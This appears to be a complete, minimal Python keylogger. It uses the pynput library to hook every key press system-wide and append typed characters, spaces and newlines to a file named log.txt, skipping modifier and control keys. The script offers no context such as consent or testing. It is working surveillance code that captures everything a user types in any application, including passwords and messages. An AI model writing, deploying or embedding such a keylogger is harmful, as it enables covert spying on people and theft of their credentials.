from pynput.keyboard import Listener, Key

IGNORED_KEYS = {
    Key.alt_l, Key.alt_r,
    Key.ctrl_l, Key.ctrl_r,
    Key.shift_l, Key.shift_r,
    Key.backspace, Key.tab,
    Key.caps_lock, Key.esc
}

def write_to_file(key):
    try:
        if key in IGNORED_KEYS:
            return
        if key == Key.space:
            letter = ' '
        elif key == Key.enter:
            letter = '\n'
        elif hasattr(key, 'char') and key.char is not None:
            letter = key.char
        else:
            return
        with open("log.txt", 'a') as f:
            f.write(letter)
    except Exception as e:
        print(f"Error: {e}")

with Listener(on_press=write_to_file) as listener:
    listener.join()
